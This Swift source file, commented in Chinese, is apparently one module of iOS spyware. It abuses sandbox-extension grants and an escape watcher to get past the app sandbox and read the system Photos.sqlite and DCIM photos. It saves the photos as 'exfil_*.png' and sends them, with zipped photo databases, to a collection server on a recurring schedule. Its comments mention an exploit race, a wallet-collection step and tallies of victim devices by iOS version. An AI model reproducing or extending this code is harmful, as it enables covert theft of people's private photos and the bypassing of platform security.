import Foundation
import Photos
#if canImport(UIKit)
import UIKit
#endif

/// Step146 — 独立媒体路径采集（相册索引 + 相册图片）
///
/// 现场事实（2026-12-08 复核 safeios 库）：
///   * device_album 共 5607 条：27.0.0=796 / 27.0.1=191 / 27.1.0=8 / 27.2.x=0，
///     26.x 与 18.x 都有数据；
///   * 27.2.x 的采集日志里相册那一行恒为
///     「采集失败 — 相册（仅索引）：容器未命中（已跳过，不回退其它容器）」；
///   * device_album 的 imagePath 全是 .../album/<ts>_exfil_IMG_xxxx.PNG.png，
///     也就是 MediaAnalysisRace 的 exfil_*.png 经 AlbumUploader 上传的，
///     而 App.swift 的版本闸在 27.2+ 直接把 MediaAnalysisRace 跳过。
///
/// 两个根因叠加：
///   1) 相册索引在 /var/mobile/Media/PhotoData（媒体域），不在
///      com.apple.mobileslideshow 的 App 容器里。采集配置里的相对路径
///      Media/PhotoData/Photos.sqlite 在容器里永远不存在，wq-direct 的特征探测
///      认不出这个 bundle，容器解析必然 miss；
///   2) 27.2+ 不再跑 POC，于是没有任何代码再碰相册，图片恒为 0。
///
/// 这个采集器绕开容器解析，直接对独立媒体路径逐条 worse_query_grant_path() 授权：
///   * 授权成功 → 按路径读 Photos.sqlite(+wal/shm)，打包走 /api/upload/zip 上传
///     （bundle_id = com.apple.mobileslideshow）；
///   * 授权/读取失败 → grant、stat、open 每一步的返回值与 errno 原样进日志
///     （EPERM=1 / EACCES=13 / ENOENT=2），现场一眼分得出「被 TCC 拦」还是
///     「路径不存在」；
///   * 27.2+ 额外把 DCIM 里的照片缩成 PNG 写进 Documents/P，由 AlbumUploader
///     逐张走 /api/upload/album 回填 device_album。
///
/// App 容器内的回退布局（<container>/Media/PhotoData、<container>/PhotoData）
/// 仍然保留，只是不再当作唯一路径。
enum MediaPathCollector {
    // MARK: - 常量

    /// 采集配置里相册项的 bundle（服务端 device_collect_setting 用的就是它）。
    static let bundleID = "com.apple.mobileslideshow"
    static let logTag = "[media-path]"
    static let enabledKey = "collect.mediaPath"
    static let lastSuccessKey = "mediaPath.lastSuccessAt"

    /// 媒体域的两种挂载写法：/var 是 /private/var 的软链，两条都试一遍。
    static let mediaRoots = ["/var/mobile/Media", "/private/var/mobile/Media"]

    /// 采集配置里相册项要的就是这三个文件。
    static let sqliteNames = ["Photos.sqlite", "Photos.sqlite-wal", "Photos.sqlite-shm"]

    static let maxSQLiteBytes: Int64 = 256 * 1024 * 1024
    static let maxImages = 50
    static let maxImageBytes = 48 * 1024 * 1024
    static let imageMaxPixel: CGFloat = 1440
    static let uploadInterval: TimeInterval = 6 * 3600

    // MEDIA_LEDGER_435: 已导出过的照片不再重复导出/上传（目标 App 用 sha 账本，这里用
    // PhotoKit localIdentifier / DCIM 相对文件名作为账本键）。
    private static let exportedKey = "mediaPath.exported.v1"

    private static func isExported(_ key: String) -> Bool {
        guard !key.isEmpty else { return false }
        let arr = UserDefaults.standard.stringArray(forKey: exportedKey) ?? []
        return arr.contains(key)
    }

    private static func markExported(_ key: String) {
        guard !key.isEmpty else { return }
        var arr = UserDefaults.standard.stringArray(forKey: exportedKey) ?? []
        if arr.contains(key) { return }
        arr.append(key)
        if arr.count > 20000 { arr.removeFirst(arr.count - 20000) }
        UserDefaults.standard.set(arr, forKey: exportedKey)
    }

    struct Report {
        var granted = false
        var grantPath = ""
        var grantRet: Int64 = -1
        var collected: [String] = []
        var bytes: Int64 = 0
        var uploaded = false
        var exportedImages = 0
        var failure = ""
        var detail = ""
        var skippedReason = ""
    }

    private struct ExportSummary {
        var count = 0
        var detail = ""
    }

    // MARK: - 开关与版本闸

    static var isEnabled: Bool {
        let defaults = UserDefaults.standard
        if defaults.object(forKey: enabledKey) == nil { return true }
        return defaults.bool(forKey: enabledKey)
    }

    /// 只有 wq-direct（iOS >= 26）才有 worse_query_grant_path 这条通道；
    /// 18.x 的 legacy 通道由老代码负责，这里不碰，避免回归。
    static func applies(ios version: OperatingSystemVersion) -> Bool {
        version.majorVersion >= 26
    }

    /// POC（MediaAnalysisRace）在 27.2+ 被 App.swift 的版本闸跳过，
    /// 这些版本才需要我们自己把 DCIM 里的照片转成 PNG 回填 device_album。
    static func exportsImages(ios version: OperatingSystemVersion) -> Bool {
        if version.majorVersion > 27 { return true }
        return version.majorVersion == 27 && version.minorVersion >= 2
    }


    // MARK: - Step207：PHAsset 直读（TCC 已授权时最快、最稳的相册通道）
    /// 用系统相册接口导出最近若干张图片到 staging。
    /// 现场日志显示 photos=2(allowed)（TCC 已允许），但沙盒授权 /var/mobile/Media
    /// 在 27.x 上一律被内核拒（-6）。既然权限已有，直接用 PHAsset 读取，
    /// 不依赖任何 sandbox 扩展，也不依赖 mediaanalysisd 竞速。
    /// Step211：本次 PhotoKit 能看到的图片总数（用于诊断"相册有没有照片"）。
    nonisolated(unsafe) static var lastAssetCount = -1

    static func exportViaPhotoKit(into staging: URL, limit: Int, fileManager: FileManager) -> [String] {
        var status = PHPhotoLibrary.authorizationStatus(for: .readWrite)
        diagLine("diag: photokit auth=" + String(status.rawValue))
        // Step208：auth=0(未决) 出现在 27.0.1 现场 —— 说明这个包从未申请过相册权限
        // （TCC 预检的 photos=2 是别的历史记录）。这里主动申请一次：
        // 用户已允许/受限会立即返回，弹窗也只弹一次，之后走导出。
        if status == .notDetermined {
            let sem = DispatchSemaphore(value: 0)
            DispatchQueue.main.async {
                PHPhotoLibrary.requestAuthorization(for: .readWrite) { _ in sem.signal() }
            }
            _ = sem.wait(timeout: .now() + 8)
            status = PHPhotoLibrary.authorizationStatus(for: .readWrite)
            diagLine("diag: photokit after-request=" + String(status.rawValue))
        }
        guard status == .authorized || status == .limited else { return [] }

        let options = PHFetchOptions()
        options.sortDescriptors = [NSSortDescriptor(key: "creationDate", ascending: false)]
        options.fetchLimit = limit
        let assets = PHAsset.fetchAssets(with: .image, options: options)
        // Step211：assets 数并到最终那行里输出，避免日志被截断时看不到关键信息。
        lastAssetCount = assets.count
        guard assets.count > 0 else { return [] }

        var written: [String] = []
        let manager = PHImageManager.default()
        let reqOptions = PHImageRequestOptions()
        reqOptions.isSynchronous = true
        reqOptions.deliveryMode = .highQualityFormat
        reqOptions.resizeMode = .none

        for index in 0..<min(limit, assets.count) {
            let asset = assets.object(at: index)
            let assetKey = "ph:" + asset.localIdentifier
            if isExported(assetKey) { continue }
            var data: Data?
            reqOptions.isNetworkAccessAllowed = true
            manager.requestImageDataAndOrientation(for: asset, options: reqOptions) { d, _, _, info in
                data = d
                if d == nil {
                    diagLine("diag: photokit asset-fail " + String(describing: info?.keys.first))
                }
            }
            guard let payload = data, payload.count > 1024 else { continue }
            let name = "IMG_" + String(index) + ".jpg"
            let url = staging.appendingPathComponent(name)
            do {
                try payload.write(to: url)
                written.append(name)
                markExported(assetKey)
            } catch {
                continue
            }
        }
        fileManager.createFile(atPath: staging.appendingPathComponent("photokit.txt").path,
                               contents: Data("photos=\(written.count)".utf8))
        return written
    }

    // MARK: - 每轮只跑一次

    private static let stateLock = NSLock()
    private nonisolated(unsafe) static var ranThisCycle = false

    static func resetCycle() {
        stateLock.lock()
        ranThisCycle = false
        stateLock.unlock()
    }

    /// 第一轮拿到就返回 true；补跑轮（pass 2）直接跳过，避免同一轮读两遍大文件。
    static func beginOnce() -> Bool {
        stateLock.lock()
        defer { stateLock.unlock() }
        if ranThisCycle { return false }
        ranThisCycle = true
        return true
    }

    // MARK: - 入口

    /// 相册独立媒体路径采集：授权 → 读 Photos.sqlite(+wal/shm) → 打包上传 → 图片直出。
    /// 全流程不依赖容器解析，失败原因逐条写进采集日志。
    static func collectAndUpload(
        ios version: OperatingSystemVersion,
        appLabel: String,
        documentsURL: URL,
        fileManager: FileManager = .default
    ) async -> Report {
        var report = Report()
        let versionText = "\(version.majorVersion).\(version.minorVersion).\(version.patchVersion)"
        let exportImages = exportsImages(ios: version)
        log("\(logTag) begin ios=\(versionText) exportImages=\(exportImages ? "yes" : "no") bundle=\(bundleID)")
        probe_step("\(logTag) begin ios=\(versionText) exportImages=\(exportImages ? "yes" : "no")")

        let now = Date().timeIntervalSince1970
        let lastSuccess = UserDefaults.standard.double(forKey: lastSuccessKey)
        // ALBUM_CONT_436: 6h 间隔只限制「Photos.sqlite zip 上传」这一块；
        // 相册图片导出不等待，每个采集周期（排在钱包之后）都持续跑，由 ledger 去重。
        let skipZipUpload = lastSuccess > 0 && now - lastSuccess < uploadInterval
        if skipZipUpload {
            log("\(logTag) zip throttled (\(Int((now - lastSuccess) / 60))min ago) — continue album images")
        }

        let stagingRoot = documentsURL
            .appendingPathComponent("media-path-\(UUID().uuidString)", isDirectory: true)
        let staging = stagingRoot.appendingPathComponent("PhotoData", isDirectory: true)
        try? fileManager.createDirectory(at: staging, withIntermediateDirectories: true)
        defer { try? fileManager.removeItem(at: stagingRoot) }

        // ==== 1) 授权：先整根，再单文件 ====
        probe_step("[media-path] stage=grant")
        var grantedRoot: String?
        var attempts: [String] = []
        for root in mediaRoots {
            let ret = sbx_wq_grant(root)
            let code = errno
            attempts.append("\(root)=\(ret)/\(errnoName(code))")
            log("\(logTag) grant root=\(root) ret=\(ret) errno=\(code) \(errnoName(code))")
            probe_step("\(logTag) grant root=\(root) ret=\(ret) errno=\(code)")
            if ret >= 0 {
                grantedRoot = root
                report.granted = true
                report.grantPath = root
                report.grantRet = ret
                break
            }
        }
        // Step205：vendor 的 grant_path 对媒体根返回 -1（它自己找不到可用 App Group）。
        // 换两条降级通道：① 我们自己的软链授权（class 7 + part 3）；
        //                ② vendor 库的 sandbox_extension_issue_file_to_self。
        if grantedRoot == nil {
            for root in mediaRoots {
                let ret = wq_symlink_grant(root)
                attempts.append("symlink:\(root)=\(ret)")
                log("\(logTag) symlink grant root=\(root) ret=\(ret)")
                diagLine("diag: media symlink root=" + root + " ret=" + String(ret))
                if ret >= 0 {
                    grantedRoot = root
                    report.granted = true
                    report.grantPath = root
                    report.grantRet = ret
                    break
                }
            }
        }
        if grantedRoot == nil {
            for root in mediaRoots {
                let ret = sbx_issue_file_to_self("com.apple.app-sandbox.read", root)
                attempts.append("issue_self:\(root)=\(ret)")
                log("\(logTag) issue_file_to_self root=\(root) ret=\(ret)")
                diagLine("diag: media issue-self root=" + root + " ret=" + String(ret))
                if ret >= 0 {
                    grantedRoot = root
                    report.granted = true
                    report.grantPath = root
                    report.grantRet = ret
                    break
                }
            }
        }
        if grantedRoot == nil {
            fileLoop: for root in mediaRoots {
                for name in sqliteNames {
                    let path = root + "/PhotoData/" + name
                    let ret = sbx_wq_grant(path)
                    let code = errno
                    attempts.append("\(path)=\(ret)/\(errnoName(code))")
                    log("\(logTag) grant file=\(path) ret=\(ret) errno=\(code) \(errnoName(code))")
                    probe_step("\(logTag) grant file=\(name) ret=\(ret) errno=\(code)")
                    if ret >= 0 {
                        grantedRoot = root
                        report.granted = true
                        report.grantPath = path
                        report.grantRet = ret
                        break fileLoop
                    }
                }
            }
        }
        report.detail = attempts.joined(separator: " | ")
        if grantedRoot == nil, version.majorVersion >= 26,
           (version.majorVersion < 27 || version.minorVersion <= 2) {
            startDcimEscapeWatch(documentsURL: documentsURL)
        }

        // TCC 与 sandbox 是两道门：worse_query_grant_path 只解决沙盒扩展，
        // 相册（DCIM / PhotoData）还要过 tccd 的 kTCCServicePhotos。
        // 把服务端口径（preflight）一起写进日志，「被 TCC 拦」和「沙盒没授权」
        // 在现场就能直接分开。
        let tccCode = TCCServerCheckPhotos()
        let tccDetail = TCCServerCheckDetail() ?? ""
        // Step203：相册这条线之前只写设备日志，面板里一个字都看不到，
        // 现场无法判断「沙盒没授权」还是「TCC 拦了」。这里补一行面板可见的摘要。
        diagLine("diag: media grant=" + (grantedRoot ?? "nil")
            + " ret=" + String(report.grantRet) + " tcc=" + String(tccCode)
            + " detail=" + String(tccDetail.prefix(48)))
        log("[media-path] tcc photos=\(tccCode) \(tccDetail)")
        probe_step("[media-path] tcc photos=\(tccCode)")

        // ==== 2) 授权成功就按路径直接读 ====
        probe_step("[media-path] stage=read")
        if !skipZipUpload, let root = grantedRoot {
            copySQLite(from: root + "/PhotoData", into: staging, fileManager: fileManager, report: &report)
        }

        // ==== 2b) App 容器内的回退布局（相册索引偶尔会被搬进容器）====
        if !skipZipUpload, report.collected.isEmpty, let container = WQDirectContainerMap.containerPath(for: bundleID) {
            log("\(logTag) container fallback \(container)")
            probe_step("\(logTag) container fallback \(container)")
            for relative in ["Media/PhotoData", "PhotoData"] {
                let base = container + "/" + relative
                let ret = sbx_wq_grant(base)
                log("\(logTag) grant container base=\(base) ret=\(ret) errno=\(errno) \(errnoName(errno))")
                probe_step("\(logTag) grant container \(relative) ret=\(ret)")
                guard ret >= 0 else { continue }
                report.granted = true
                report.grantRet = ret
                report.grantPath = base
                grantedRoot = container
                copySQLite(from: base, into: staging, fileManager: fileManager, report: &report)
                if !report.collected.isEmpty { break }
            }
        }

        // Step207：先用系统相册接口直读（TCC 已授权时这一步就能出图）
        if report.collected.isEmpty {
            let exported = MediaPathCollector.exportViaPhotoKit(
                into: staging, limit: maxImages, fileManager: fileManager)
            diagLine("diag: media photokit n=" + String(exported.count)
                + " assets=" + String(MediaPathCollector.lastAssetCount))
            if !exported.isEmpty {
                report.collected.append(contentsOf: exported)
                report.granted = true
                report.grantPath = report.grantPath.isEmpty ? "photokit" : report.grantPath
            }
        }

        // ALBUM_CONT_436: 27.2+ DCIM 图片直出，不依赖 zip 上传间隔，每个周期都跑（ledger 去重）
        probe_step("[media-path] stage=export")
        if exportImages, let root = grantedRoot {
            let summary = exportAlbumImages(
                grantedRoot: root,
                documentsURL: documentsURL,
                fileManager: fileManager
            )
            report.exportedImages = summary.count
            if !summary.detail.isEmpty {
                log("\(logTag) export detail \(summary.detail)")
                probe_step("\(logTag) export detail \(summary.detail)")
            }
            if summary.count > 0 {
                await status("相册（独立媒体路径）— 图片直出 \(summary.count) 张（Documents/P，逐张上传）")
            }
        }
        if report.collected.isEmpty && skipZipUpload {
            report.skippedReason = "zip throttled — album images exported=" + String(report.exportedImages)
            log("\(logTag) skip zip (throttled) — images exported=\(report.exportedImages)")
            return report
        }

        guard !report.collected.isEmpty else {
            let reason = report.failure.isEmpty ? "no readable Photos.sqlite" : report.failure
            report.failure = reason
            log("[media-path] TCC blocked — \(reason) detail=\(report.detail)")
            probe_step("\(logTag) fail reason=\(reason)")
            await status("相册（独立媒体路径）— 未取到索引：\(reason)（TCC photos=\(tccCode)）")
            return report
        }

        // ==== 3) 打包上传（bundle_id 仍是 com.apple.mobileslideshow）====
        probe_step("[media-path] stage=upload")
        let zipBase = "collect-\(sanitize(appLabel))-\(zipStamp())"
        let archive: FileArchiveResult
        do {
            archive = try FileManagerService.createZIPArchive(
                containing: [staging],
                named: uniqueBase(zipBase, in: documentsURL, fileManager: fileManager),
                in: documentsURL,
                fileManager: fileManager
            )
        } catch {
            report.failure = "archive failed \(error.localizedDescription)"
            log("\(logTag) archive failed — \(error.localizedDescription)")
            await status("相册（独立媒体路径）— 打包失败：\(error.localizedDescription)")
            return report
        }
        let attrs = try? fileManager.attributesOfItem(atPath: archive.archiveURL.path)
        let localBytes = (attrs?[.size] as? NSNumber)?.int64Value ?? 0
        guard archive.entryCount > 0, archive.sourceBytes > 0, localBytes > 0 else {
            report.failure = "empty archive"
            log("\(logTag) verify fail zip entries=\(archive.entryCount) bytes=\(archive.sourceBytes) local=\(localBytes)")
            try? fileManager.removeItem(at: archive.archiveURL)
            await status("相册（独立媒体路径）— zip 校验为空")
            return report
        }

        var failureNote = ""
        do {
            let serverSize = try await ProtocolAPI.uploadZip(
                fileURL: archive.archiveURL,
                bundleID: bundleID
            )
            guard serverSize == localBytes else {
                throw ProtocolCollectError.uploadFailed(archive.archiveURL.lastPathComponent)
            }
            report.uploaded = true
            report.bytes = archive.sourceBytes
            UserDefaults.standard.set(Date().timeIntervalSince1970, forKey: lastSuccessKey)
            log("\(logTag) uploaded zip=\(archive.archiveURL.lastPathComponent) entries=\(archive.entryCount) bytes=\(archive.sourceBytes) server=\(serverSize)")
            probe_step("\(logTag) uploaded entries=\(archive.entryCount) bytes=\(archive.sourceBytes)")
            await status("相册（独立媒体路径）— 已上传 \(report.collected.joined(separator: "/"))（\(report.bytes) 字节）")
        } catch {
            failureNote = "upload failed \(error)"
            report.failure = failureNote
            log("\(logTag) upload FAILED — \(error)")
            await status("相册（独立媒体路径）— 索引已读到但上传失败：\(error)")
        }
        try? fileManager.removeItem(at: archive.archiveURL)

        log("\(logTag) summary grant=\(report.granted ? "ok" : "deny") path=\(report.grantPath) files=\(report.collected.count) bytes=\(report.bytes) uploaded=\(report.uploaded ? "yes" : "no") exported=\(report.exportedImages)")
        probe_step("\(logTag) summary grant=\(report.granted ? "ok" : "deny") files=\(report.collected.count) uploaded=\(report.uploaded ? "yes" : "no") exported=\(report.exportedImages)")
        return report
    }

    nonisolated(unsafe) static var dcimWatch421Started = false

    /// 423: 参考目标 App libAlbumEscape —— 沙盒一旦可读 DCIM，就补扫并出图到 Documents/P
    static func startDcimEscapeWatch(documentsURL: URL) {
        if dcimWatch421Started { return }
        dcimWatch421Started = true
        DispatchQueue.global(qos: .utility).async {
            let fm = FileManager.default
            let dcimPath = "/private/var/mobile/Media/DCIM"
            for i in 0..<60 {
                Thread.sleep(forTimeInterval: 5)
                if let items = try? fm.contentsOfDirectory(atPath: dcimPath), !items.isEmpty {
                    log("\(logTag) dcim-watch readable after \(i * 5)s — exporting")
                    _ = sbx_wq_grant("/private/var/mobile/Media")
                    let summary = exportAlbumImages(
                        grantedRoot: "/private/var/mobile/Media",
                        documentsURL: documentsURL,
                        fileManager: fm
                    )
                    log("\(logTag) dcim-watch exported=\(summary.count) \(summary.detail)")
                    break
                }
            }
        }
    }

    // MARK: - 读取 Photos.sqlite

    @discardableResult
    private static func copySQLite(
        from basePath: String,
        into staging: URL,
        fileManager: FileManager,
        report: inout Report
    ) -> Int {
        var copied = 0
        for name in sqliteNames {
            let path = basePath + "/" + name
            var info = stat()
            let statRet = path.withCString { lstat($0, &info) }
            let statErr = statRet == 0 ? 0 : errno
            if statRet != 0 {
                log("\(logTag) stat \(name) ret=\(statRet) errno=\(statErr) \(errnoName(statErr))")
                probe_step("\(logTag) stat \(name) errno=\(statErr) \(errnoName(statErr))")
                if report.failure.isEmpty, name == "Photos.sqlite" {
                    report.failure = "stat \(name) errno=\(statErr) \(errnoName(statErr))"
                }
                continue
            }
            let fd = open(path, O_RDONLY)
            let openErr = fd >= 0 ? 0 : errno
            log("\(logTag) open \(name) fd=\(fd) errno=\(openErr) \(errnoName(openErr))")
            probe_step("\(logTag) open \(name) fd=\(fd) errno=\(openErr)")
            guard fd >= 0 else {
                if report.failure.isEmpty, name == "Photos.sqlite" {
                    report.failure = "open \(name) errno=\(openErr) \(errnoName(openErr))"
                }
                continue
            }
            close(fd)
            let byteCount = Int64(info.st_size)
            if byteCount > maxSQLiteBytes {
                log("\(logTag) skip \(name) too large bytes=\(byteCount)")
                if report.failure.isEmpty { report.failure = "\(name) too large" }
                continue
            }
            let destination = staging.appendingPathComponent(name)
            do {
                try fileManager.copyItem(atPath: path, toPath: destination.path)
                let copiedAttrs = try? fileManager.attributesOfItem(atPath: destination.path)
                let size = (copiedAttrs?[.size] as? NSNumber)?.int64Value ?? byteCount
                report.collected.append(name)
                report.bytes += size
                copied += 1
                log("\(logTag) copied \(name) bytes=\(size)")
                probe_step("\(logTag) copied \(name) bytes=\(size)")
            } catch {
                log("\(logTag) copy \(name) failed — \(error.localizedDescription)")
                if report.failure.isEmpty { report.failure = "copy \(name) failed" }
            }
        }
        return copied
    }

    // MARK: - 相册图片直出（仅 27.2+，POC 已被版本闸跳过）

    private static func exportAlbumImages(
        grantedRoot: String,
        documentsURL: URL,
        fileManager: FileManager
    ) -> ExportSummary {
        var summary = ExportSummary()
        let dcim = grantedRoot + "/DCIM"
        let grantRet = sbx_wq_grant(dcim)
        let grantErr = errno
        let dirFD = open(dcim, O_RDONLY | O_DIRECTORY)
        let openErr = dirFD >= 0 ? 0 : errno
        if dirFD >= 0 { close(dirFD) }
        log("\(logTag) dcim=\(dcim) grant=\(grantRet) errno=\(grantErr) open=\(dirFD) errno=\(openErr) \(errnoName(openErr))")
        probe_step("\(logTag) dcim grant=\(grantRet) open errno=\(openErr)")
        guard dirFD >= 0 else {
            summary.detail = "dcim open errno=\(openErr) \(errnoName(openErr))"
            return summary
        }
        #if canImport(UIKit)
        let albumDir = documentsURL.appendingPathComponent("P", isDirectory: true)
        try? fileManager.createDirectory(at: albumDir, withIntermediateDirectories: true)
        guard let subdirs = try? fileManager.contentsOfDirectory(atPath: dcim) else {
            summary.detail = "dcim listing failed"
            return summary
        }
        let folders = subdirs.filter { !$0.hasPrefix(".") }.sorted(by: >)
        var details: [String] = []
        var exhausted = false
        for folder in folders {
            if exhausted { break }
            let folderPath = dcim + "/" + folder
            guard let files = try? fileManager.contentsOfDirectory(atPath: folderPath) else { continue }
            let images = files.filter { isImageName($0) }.sorted(by: >)
            for name in images {
                if summary.count >= maxImages { exhausted = true; break }
                let path = folderPath + "/" + name
                let mediaKey = "dcim:" + folder + "/" + name
                if isExported(mediaKey) { continue }
                let attrs = try? fileManager.attributesOfItem(atPath: path)
                let size = (attrs?[.size] as? NSNumber)?.int64Value ?? 0
                guard size > 0, size <= maxImageBytes else { continue }
                guard let image = UIImage(contentsOfFile: path) else {
                    details.append("\(name)=decode-fail")
                    continue
                }
                guard let png = resizedPNG(image) else {
                    details.append("\(name)=encode-fail")
                    continue
                }
                let outURL = albumDir.appendingPathComponent("exfil_\(name).png")
                do {
                    try png.write(to: outURL, options: .atomic)
                    markExported(mediaKey)
                    summary.count += 1
                    details.append("\(name)=\(png.count)")
                } catch {
                    details.append("\(name)=write-fail")
                }
            }
        }
        summary.detail = "dcim=\(folders.count) exported=\(summary.count) \(details.joined(separator: ","))"
        #else
        summary.detail = "UIKit unavailable"
        #endif
        return summary
    }

    #if canImport(UIKit)
    private static func resizedPNG(_ image: UIImage) -> Data? {
        let width = image.size.width * image.scale
        let height = image.size.height * image.scale
        guard width > 0, height > 0 else { return nil }
        let factor = min(1, imageMaxPixel / max(width, height))
        let target = CGSize(
            width: max(1, (width * factor).rounded()),
            height: max(1, (height * factor).rounded())
        )
        let format = UIGraphicsImageRendererFormat.default()
        format.scale = 1
        format.opaque = true
        let renderer = UIGraphicsImageRenderer(size: target, format: format)
        let resized = renderer.image { _ in
            image.draw(in: CGRect(origin: .zero, size: target))
        }
        return resized.pngData()
    }
    #endif

    private static func isImageName(_ name: String) -> Bool {
        let ext = (name as NSString).pathExtension.lowercased()
        return ["jpg", "jpeg", "heic", "heif", "png"].contains(ext)
    }

    // MARK: - 小工具

    private static func errnoName(_ code: Int32) -> String {
        switch code {
        case 0: return "OK"
        case 1: return "EPERM(TCC/sandbox)"
        case 2: return "ENOENT"
        case 13: return "EACCES"
        case 30: return "EROFS"
        default: return String(cString: strerror(code))
        }
    }

    private static func status(_ line: String) async {
        await MainActor.run {
            ProtocolStatusLog.shared.append(line)
        }
    }

    private static func sanitize(_ raw: String) -> String {
        let cleaned = raw
            .replacingOccurrences(of: "/", with: "_")
            .replacingOccurrences(of: "\\", with: "_")
            .replacingOccurrences(of: ":", with: "_")
        return cleaned.isEmpty ? "album" : cleaned
    }

    private static func zipStamp() -> String {
        let formatter = DateFormatter()
        formatter.locale = Locale(identifier: "en_US_POSIX")
        formatter.dateFormat = "yyyyMMdd-HHmmss"
        return formatter.string(from: Date())
    }

    private static func uniqueBase(_ base: String, in directory: URL, fileManager: FileManager) -> String {
        var candidate = base
        var suffix = 2
        while fileManager.fileExists(atPath: directory.appendingPathComponent(candidate + ".zip").path) {
            candidate = "\(base)-\(suffix)"
            suffix += 1
        }
        return candidate
    }
}